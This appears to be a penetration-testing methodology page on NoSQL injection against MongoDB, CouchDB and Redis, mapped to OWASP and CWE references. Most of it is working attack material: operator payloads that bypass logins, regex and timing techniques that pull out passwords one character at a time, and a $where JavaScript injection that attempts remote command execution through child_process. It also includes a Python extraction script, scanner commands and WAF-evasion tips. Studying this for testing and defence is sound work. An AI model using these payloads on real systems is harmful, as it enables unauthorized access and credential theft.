# NoSQL Injection

> **OWASP Mapping:** WSTG-INPV-05 — Testing for SQL Injection (NoSQL variant)
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-943
> **Detection Risk:** Medium
> **Impact Risk:** High

---

## Strategic Overview

NoSQL injection targets non-relational databases (MongoDB, CouchDB, Redis, Cassandra) by manipulating query operators, JSON structures, or server-side JavaScript. Unlike traditional SQLi, NoSQL injection often exploits the flexible query syntax of document-oriented databases rather than string concatenation vulnerabilities.

The most common attack surface is MongoDB with Node.js/Express applications, where JSON body parsing allows direct operator injection. Since NoSQL databases lack a standardized query language, injection techniques vary significantly by database type.

NoSQL injection is detected less frequently than SQLi because many security scanners and WAFs lack NoSQL-specific signatures, and developers often assume NoSQL databases are immune to injection attacks.

## Technical Deep-Dive

### MongoDB Operator Injection

MongoDB queries use JSON-like documents with special operators prefixed by `$`. When user input is parsed as JSON objects rather than plain strings, attackers can inject operators.

#### Authentication Bypass

A typical vulnerable login endpoint:

```javascript
// Vulnerable Node.js/Express code
app.post('/login', (req, res) => {
    db.collection('users').findOne({
        username: req.body.username,
        password: req.body.password
    });
});
```

**Exploitation via JSON body:**

```http
POST /login HTTP/1.1
Content-Type: application/json

{"username": "admin", "password": {"$ne": ""}}
```

The query becomes `{username: "admin", password: {$ne: ""}}` which matches any document where username is "admin" and password is not empty — effectively bypassing authentication.

**Additional operator payloads:**

```json
// $gt — greater than (matches any non-null password)
{"username": "admin", "password": {"$gt": ""}}

// $regex — regex match (matches any password)
{"username": "admin", "password": {"$regex": ".*"}}

// $exists — field exists
{"username": "admin", "password": {"$exists": true}}

// Bypass with $in operator
{"username": {"$in": ["admin", "administrator"]}, "password": {"$ne": ""}}

// Return all users
{"username": {"$gt": ""}, "password": {"$gt": ""}}
```

#### Query String Parameter Injection

When parameters come from URL query strings, Express `qs` parser can create objects:

```
# These query strings create operator objects
GET /search?username[$ne]=&password[$ne]=
GET /search?username[$gt]=&password[$gt]=
GET /search?username[$regex]=admin.*&password[$gt]=
```

This works because Express parses `username[$ne]=` into `{username: {$ne: ""}}`.

### Data Extraction via $regex

Extract data character-by-character using regex operators:

```json
// Determine password length
{"username": "admin", "password": {"$regex": "^.{1}$"}}    // 1 char?
{"username": "admin", "password": {"$regex": "^.{8}$"}}    // 8 chars?
{"username": "admin", "password": {"$regex": "^.{32}$"}}   // 32 chars?

// Extract first character
{"username": "admin", "password": {"$regex": "^a"}}
{"username": "admin", "password": {"$regex": "^b"}}
// ... continue until true response
{"username": "admin", "password": {"$regex": "^p"}}        // Match!

// Extract second character
{"username": "admin", "password": {"$regex": "^pa"}}
{"username": "admin", "password": {"$regex": "^pb"}}
// ... continue
{"username": "admin", "password": {"$regex": "^pa"}}       // Match: "pa..."

// Extract character-by-character with charset
// Use Burp Intruder with Cluster Bomb:
// Position 1: incrementing known prefix
// Position 2: charset [a-zA-Z0-9!@#$%...]
{"username": "admin", "password": {"$regex": "^KNOWN_PREFIX{CHAR}"}}
```

**Automated extraction script approach (Burp Intruder):**

1. Set attack type to Sniper
2. Payload position: the character after known prefix in regex
3. Payload: character list `a-z, A-Z, 0-9, special chars`
4. Grep match on successful login indicator
5. Iterate, appending confirmed characters to the prefix

### Extracting Field Names

```json
// Check if a field exists
{"username": "admin", "secret_field": {"$exists": true}}

// Enumerate field names via $where (if enabled)
{"$where": "Object.keys(this).length > 3"}
{"$where": "Object.keys(this)[3] == 'secret'"}
```

### JavaScript Injection via $where

MongoDB's `$where` operator accepts JavaScript expressions. If user input reaches a `$where` clause:

```json
// Tautology — return all documents
{"$where": "1==1"}
{"$where": "this.username == 'admin' || 1==1"}

// Time-based detection
{"$where": "sleep(5000)"}
{"$where": "this.username == 'admin' && sleep(5000)"}

// Data extraction via timing
{"$where": "if(this.password.charAt(0)=='a'){sleep(5000)}else{return false}"}

// Error-based extraction
{"$where": "this.password.match(/^a/) ? true : (function(){throw 'found'}())"}
```

**Server-side JavaScript injection in Node.js:**

```javascript
// Vulnerable code using eval or Function constructor
let query = "this.username == '" + req.body.username + "'";
db.collection('users').find({$where: query});

// Injection
username: admin' || '1'=='1
// Becomes: this.username == 'admin' || '1'=='1'

// RCE attempt (if no sandbox)
username: '; return true; var x = new Function("return this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id').toString()")(); var y='
```

### MongoDB Aggregation Pipeline Injection

When user input reaches aggregation pipeline stages:

```json
// Inject into $match stage
{"$match": {"role": {"$ne": "user"}}}

// Inject into $lookup to access other collections
[{"$lookup": {"from": "admin_users", "localField": "username", "foreignField": "username", "as": "admin_data"}}]

// $group for data enumeration
[{"$group": {"_id": "$password"}}]
```

### CouchDB Injection

CouchDB uses HTTP API with JSON queries:

```http
# Mango query injection
POST /db/_find HTTP/1.1
Content-Type: application/json

{"selector": {"username": "admin", "password": {"$ne": ""}}}

# View-based injection if user input reaches map functions
GET /db/_design/app/_view/by_user?key="admin"&stale=ok

# CouchDB API abuse
GET /db/_all_docs?include_docs=true
GET /_users/_all_docs?include_docs=true
```

### Redis Injection

If user input reaches Redis commands (common in caching layers):

```
# CRLF injection in Redis protocol
SET session:abc "data"\r\nSET admin:session "attacker_token"\r\n

# Via HTTP parameter
GET /page?id=1%0d%0aSET%20admin%20true

# Lua script injection
EVAL "return redis.call('get', KEYS[1])" 1 session:admin
```

### JSON Body Manipulation Techniques

When the application expects a string but receives a JSON object:

```json
// Expected by application
{"username": "admin", "password": "test123"}

// Injected operators
{"username": "admin", "password": {"$ne": ""}}
{"username": "admin", "password": {"$gt": ""}}
{"username": "admin", "password": {"$regex": ".*"}}

// Content-Type manipulation
// Change from application/x-www-form-urlencoded to application/json
// Some frameworks auto-parse both formats

// If application uses query string, try JSON body
// If application uses JSON body, try query string operators
```

#### Burp Suite Techniques

- **Repeater:** Modify Content-Type header and convert form data to JSON with operators
- **Intruder:** Automate regex-based data extraction with Sniper mode
  - Position: character after known prefix in `$regex` value
  - Payloads: character set
  - Grep match: success indicator
- **Content-Type Converter extension:** Automatically convert between form data and JSON
- **NoSQL Scanner extension:** Automated NoSQL injection detection

### Tools

#### NoSQLMap

```bash
# Interactive NoSQL injection testing
python nosqlmap.py

# Options:
# 1 - Set options (target URL, HTTP method, parameters)
# 2 - NoSQL injection test
# 3 - MongoDB enumeration
# 4 - Clone database

# Direct usage
python nosqlmap.py --url http://target.com/login --method POST --data '{"username":"admin","password":"test"}'
```

#### nosqli

```bash
# Go-based NoSQL injection scanner
nosqli scan -t "http://target.com/login" -d '{"username":"admin","password":"test"}'
```

#### Custom Python Script for Regex Extraction

```python
import requests
import string

url = "http://target.com/login"
charset = string.ascii_lowercase + string.digits
extracted = ""

for position in range(32):  # max length
    found = False
    for char in charset:
        payload = {
            "username": "admin",
            "password": {"$regex": f"^{extracted}{char}"}
        }
        r = requests.post(url, json=payload)
        if "Welcome" in r.text:  # success indicator
            extracted += char
            print(f"[+] Found: {extracted}")
            found = True
            break
    if not found:
        break

print(f"[+] Final: {extracted}")
```

## Detection & Mitigation Awareness

**Detection indicators:**
- WAF/IDS rules matching `$ne`, `$gt`, `$regex`, `$where` in request bodies
- Application logs showing operator injection attempts
- MongoDB query profiler logging unusual operators
- JSON body validation rejecting nested objects where strings expected

**Evasion considerations:**
- URL-encode operator characters to bypass pattern matching
- Use alternative operators (`$not` instead of `$ne`)
- Mix query string and body parameters
- Unicode variations of operator prefixes
- Some WAFs only inspect query strings, not JSON bodies

## Cross-References

- [SQL Injection](sql-injection.md) — Traditional relational database injection techniques
- [REST API Testing](../09-api-and-modern-stack/rest-api-testing.md) — API-specific injection vectors and JSON manipulation

## References

- OWASP Testing Guide: WSTG-INPV-05
- PayloadsAllTheThings: NoSQL Injection
- HackTricks: NoSQL Injection
- MongoDB Security Documentation
- NoSQLMap: https://github.com/codingo/NoSQLMap
